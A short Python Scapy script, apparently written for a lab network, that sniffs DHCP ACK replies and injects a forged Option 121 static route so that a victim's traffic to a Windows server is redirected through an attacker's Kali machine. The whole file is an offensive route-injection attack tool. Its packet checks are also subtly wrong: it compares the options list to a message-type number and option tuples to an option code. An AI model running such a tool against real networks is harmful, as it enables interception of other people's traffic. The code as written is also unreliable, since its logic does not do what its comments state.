from scapy.all import *

# SYSTEM CONFIGURATION (Modify these values to match your lab environment)
INTERFACE = "eth0"  # The External network interface of Kali connected to Ubuntu/pfSense

# Pre-calculated Option 121 byte string (RFC 3442 format):
# Route to Windows Server (192.168.0.100/32) via Kali Linux Gateway (10.10.0.113)
OPTION_121_DATA = b'\x20\xc0\xa8\x00\x64\x0a\x0a\x00\x71'

def manipulate_dhcp(pkt):
    # Check if the packet contains a DHCP layer and is a DHCP ACK packet (options=5)
    if pkt.haslayer(DHCP) and pkt[DHCP].options == 5:
        print(f"\n[+] Detected DHCP ACK packet destined for Ubuntu (MAC: {pkt[Ether].dst})")
        
        old_options = pkt[DHCP].options
        new_options = []
        
        # Iterate through old options to filter out the 'end' marker or any existing Option 121
        for opt in old_options:
            if isinstance(opt, tuple):
                if opt == 121: # Remove existing Option 121 if present
                    continue
            if opt == 'end':
                continue
            new_options.append(opt)
            
        # MANIPULATION STEP: Inject the malicious Option 121 before the 'end' marker
        new_options.append((121, OPTION_121_DATA))
        new_options.append('end')
        
        # Apply the modified options list back to the DHCP packet
        pkt[DHCP].options = new_options
        
        # Delete length and checksum fields so Scapy can automatically recalculate them correctly
        del pkt[IP].len
        del pkt[IP].chksum
        del pkt[UDP].len
        del pkt[UDP].chksum
        
        # Forward the manipulated packet back onto the network to the Ubuntu victim
        sendp(pkt, iface=INTERFACE, verbose=False)
        print("[->] Manipulation SUCCESSFUL! Injected Option 121 (Static route to Windows Server via Kali)")

print(f"[*] Sniffing and waiting for DHCP packets on interface {INTERFACE}...")
# Filter UDP traffic originating from DHCP Server/Relay (port 67) to DHCP Client (port 68)
sniff(iface=INTERFACE, filter="udp port 67 and dst port 68", prn=manipulate_dhcp, store=0)
